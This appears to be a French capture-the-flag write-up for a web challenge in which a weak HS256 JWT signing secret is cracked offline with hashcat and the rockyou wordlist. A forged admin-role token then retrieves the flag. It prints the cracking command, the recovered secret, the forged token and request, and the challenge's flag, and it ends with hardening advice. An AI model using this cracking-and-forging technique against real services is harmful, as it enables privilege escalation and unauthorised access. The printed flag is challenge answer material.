---
title: "ESIG Tech Arena CTF 2026 : web-jwt"
description: "Casser un secret HS256 faible avec hashcat, puis forger un token admin."
date: 2026-10-02 12:00:00 +0000
categories: [Writeups, ESIG Tech Arena CTF 2026]
hidden: true
tags: [ctf, esig-tech-arena, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | ESIG Tech Arena CTF 2026 |
| **Catégorie** | Web |
| **Équipe** | Chibrax2000 |
| **Cible** | `https://chal-21-web-jwt.ctf.esig.tg` |
| **Flag** | `ESIGctf{jwT_w34k_s3cr3t}` |
| **Résolu par** | **Dooom** |

---

**Contexte :** Portail VIP de l'Agence. Un jeton `invite` est fourni ; l'accès au coffre (`/vault`) est réservé au rôle admin.

---

## 1. Reconnaissance

La page d'accueil indique la marche à suivre :

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-web-jwt/image_9.png)
{: .shadow .rounded-10 }

```
Obtenez votre jeton : /login?user=invite
Puis accédez à /vault?token=<jwt>. Réservé au rôle admin.
```

Requête sur `/login?user=invite` :

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-web-jwt/image_10.png)
{: .shadow .rounded-10 }

```json
{
  "hint": "le secret de signature est un mot de passe tres courant (top rockyou)",
  "token": "eyJhbGciOiAiSFMyNTYiLCAidHlwIjogIkpXVCJ9.eyJ1c2VyIjogImludml0ZSIsICJyb2xlIjogImd1ZXN0IiwgImlhdCI6IDE3ODk2NDk5NjR9.gs8Zpht_ZNdweP28wvosg-VulToevcVn8ej2zbZi2qI"
}
```

Le champ `hint` est explicite : le secret HMAC utilisé pour signer le JWT (`alg: HS256`) est un mot de passe courant, présent dans la wordlist **rockyou.txt**.

Décodage du token (header + payload) :

```json
// Header
{ "alg": "HS256", "typ": "JWT" }

// Payload
{ "user": "invite", "role": "guest", "iat": 1789649964 }
```

-> Rôle `guest`. Pour accéder au vault, il faut un token avec `role: admin`, mais signé correctement avec le même secret.

## 2. Crack du secret HMAC

Avec le token en HS256, une attaque par dictionnaire directe est possible via **hashcat** (mode `16500`, JWT) :

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-web-jwt/image_11.png)
{: .shadow .rounded-10 }

```bash
export token=eyJhbGciOiAiSFMyNTYiLCAidHlwIjogIkpXVCJ9.eyJ1c2VyIjogImludml0ZSIsICJyb2xlIjogImd1ZXN0IiwgImlhdCI6IDE3ODk2NDk5NjR9.gs8Zpht_ZNdweP28wvosg-VulToevcVn8ej2zbZi2qI

hashcat -a 0 -m 16500 $token /usr/share/wordlists/rockyou.txt
```

**Résultat :**

```
Status..........: Cracked
...eyJ1c2VyIjogImludml0ZSIsICJyb2xlIjogImd1ZXN0IiwgImlhdCI6IDE3ODk2NDk5NjR9.gs8Zpht_...:sunshine
```

-> Secret HMAC trouvé : **`sunshine`**.

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-web-jwt/image_12.png)
{: .shadow .rounded-10 }

Vérification sur un JWT debugger (ex. jwt.io) : token collé, secret `sunshine` renseigné -> **"Signature Verified"** confirmé.

## 3. Forge du token admin

Le secret étant connu, il devient possible de modifier le payload et de **re-signer légitimement** le token (contrairement à une attaque d'alg confusion, ici on a directement cassé le vrai secret).

Modification du payload :

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-web-jwt/image_13.png)
{: .shadow .rounded-10 }

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-web-jwt/image_14.png)
{: .shadow .rounded-10 }

```json
{
  "user": "invite",
  "role": "admin",
  "iat": 1789649964
}
```

Signature avec le secret `sunshine` (via un JWT encoder) :

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiaW52aXRlIiwicm9sZSI6ImFkbWluIiwiaWF0IjoxNzg5NjQ5OTY0fQ.PjaGoGAU3Tq2BCX3mQinoD4won-LtJqwYR3c6LUv7Zw
```

## 4. Accès au vault

```
GET /vault?token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiaW52aXRlIiwicm9sZSI6ImFkbWluIiwiaWF0IjoxNzg5NjQ5OTY0fQ.PjaGoGAU3Tq2BCX3mQinoD4won-LtJqwYR3c6LUv7Zw
```

**Réponse :**

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-web-jwt/image_15.png)
{: .shadow .rounded-10 }

```json
{
  "message": "Bienvenue, invite",
  "flag": "ESIGctf{jwT_w34k_s3cr3t}"
}
```

## 5. Points clés à retenir

- **HS256 dépend entièrement de la robustesse du secret** : contrairement à RS256 (paire de clés asymétrique), un secret HMAC faible ou courant est crackable hors-ligne par dictionnaire, sans aucune interaction avec le serveur.
- **hashcat mode 16500** est fait exactement pour ce cas : cracker le secret de signature d'un JWT HS256/HS384/HS512.
- Une fois le secret trouvé, il n'y a plus besoin d'exploiter une confusion d'algorithme : on peut signer *légitimement* n'importe quel payload, y compris élever ses propres privilèges (`role: guest` -> `role: admin`).
- **Recommandation de durcissement** : utiliser un secret HMAC long et aléatoire (≥256 bits, généré cryptographiquement), ou privilégier RS256/ES256 avec rotation de clés pour éviter ce type d'attaque par dictionnaire hors-ligne.

## 6. Flag

```
ESIGctf{jwT_w34k_s3cr3t}
```

---

*Challenge résolu par **Dooom***
